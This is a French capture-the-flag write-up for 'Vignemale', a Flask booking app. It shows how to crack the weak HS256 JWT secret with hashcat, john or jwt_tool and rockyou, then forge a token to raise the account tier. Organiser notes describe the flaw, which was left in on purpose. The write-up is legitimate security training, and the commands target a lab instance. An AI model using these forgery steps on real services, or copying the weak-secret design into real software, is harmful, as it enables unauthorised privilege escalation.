# Vignemale — write-up

**Catégorie** : Web · **Points** : 150 · **Type** : à la demande (une instance Flask par équipe) · **Flag** : `pyr-ctf{s3cr3t_f41bl3_d0rt0ir_c0mplet-<12 hex>}`, propre
à chaque équipe.

## Lancer le challenge

```sh
docker build --build-arg FLAG="pyr-ctf{s3cr3t_f41bl3_d0rt0ir_c0mplet-0123456789ab}" -t vignemale .
docker run --rm -p 5000:5000 vignemale
```

Puis http://localhost:5000.

## Énoncé (résumé)

Le Refuge du Vignemale (2651 m) réserve ses 58 couchages aux membres **Habitués**, et les
adhésions sont closes. Le joueur n'a qu'un compte Randonneur et doit quand même obtenir sa
nuitée.

## Résolution

### 1. Reconnaissance

On crée un compte. Le site pose un cookie `vignemale_session` :

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInRpZXIiOiJyYW5kb25uZXVyIiwiaWF0IjoxNzk1MjkxMTExfQ.<signature>
```

C'est un JWT : `{"alg":"HS256","typ":"JWT"}` / `{"sub":"alice","tier":"randonneur","iat":...}`.
« Mon compte » affiche `Formule : Randonneur`, et une réservation renvoie un **403** : « La
réservation en ligne est réservée aux membres Habitués de la Cordée Pyrénéenne. » Il faut donc
un jeton avec `tier: habitue`.

### 2. Ce qui ne marche pas

- Modifier le payload sans re-signer : signature invalide, on est déconnecté.
- `alg: none` (`jwt_tool <jwt> -X a`) : refusé, le serveur n'accepte que HS256.

### 3. Casser le secret

HS256 avec un secret humain se casse hors ligne :

```sh
echo -n '<jwt>' > jwt.txt
hashcat -m 16500 jwt.txt rockyou.txt          # -> montagne
# ou
john --wordlist=rockyou.txt --format=HMAC-SHA256 jwt.txt
# ou
python3 jwt_tool.py '<jwt>' -C -d rockyou.txt
```

Le secret est **`montagne`** (ligne 182 117 de rockyou, trouvé en quelques secondes).

### 4. Re-signer et réserver

```sh
python3 -c 'import jwt; print(jwt.encode({"sub": "alice", "tier": "habitue"}, "montagne", algorithm="HS256"))'
```

On remplace le cookie dans le navigateur (ou sur jwt.io, avec le secret `montagne`).
« Mon compte » affiche alors `Formule : Habitué`. On réserve une date entre le 30 mai et le
10 octobre 2027 : la confirmation affiche **Code de réservation : `pyr-ctf{...}`**.

Solve automatique (stdlib uniquement) :

```sh
python3 solve.py https://<instance> rockyou.txt
```

## Notes organisateurs

- Faille : `tokens.SECRET` (`tokens.py`). La vérification elle-même est correcte. Si le secret
  change, il doit rester un mot de rockyou.
- La réservation ne lit que le claim `tier` du jeton, normalisé (`Habitué`, `HABITUE` et
  `habitue` passent tous) et jamais la base des comptes : un `sub` inventé fonctionne.
- Le flag vient de la variable d'environnement `FLAG` passée au lancement, avec repli
  sur `/app/flag.txt` (`ARG FLAG` du Dockerfile).
- Un seul worker gunicorn (8 threads) : les comptes sont en mémoire, dans le processus.
  Redémarrer l'instance efface les comptes, ce qui est sans conséquence pour le joueur.
- Environ 35 Mo de RAM par instance.
